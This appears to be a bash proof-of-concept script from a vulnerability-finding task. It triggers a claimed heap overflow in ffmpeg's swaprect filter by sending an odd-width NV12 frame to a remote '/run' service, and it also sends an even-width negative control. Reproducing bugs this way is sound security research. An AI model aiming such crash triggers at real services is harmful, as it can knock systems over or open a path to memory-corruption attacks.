#!/usr/bin/env bash
# ffmpeg-old-asan win: vf_swaprect writes a full chroma row into a buffer sized for luma width.
# Usage: ./repro.sh <host> <port>        (defaults to $HOST:$PORT)
set -u
H=${1:-${HOST:?}}; P=${2:-${PORT:?}}

# crash: 17-wide NV12 frame, rect covering the full frame
curl -s -m 40 --form-string 'args=-f lavfi -i color=s=17x17:d=1 -vf format=nv12,swaprect=w=17:h=17:x1=0:y1=0:x2=0:y2=0 -f null -' \
  -F tool=ffmpeg "http://$H:$P/run"

# negative control: same filter, even width, no overflow
curl -s -m 40 --form-string 'args=-f lavfi -i color=s=16x16:d=1 -vf format=nv12,swaprect=w=16:h=16:x1=0:y1=0:x2=0:y2=0 -f null -' \
  -F tool=ffmpeg "http://$H:$P/run"
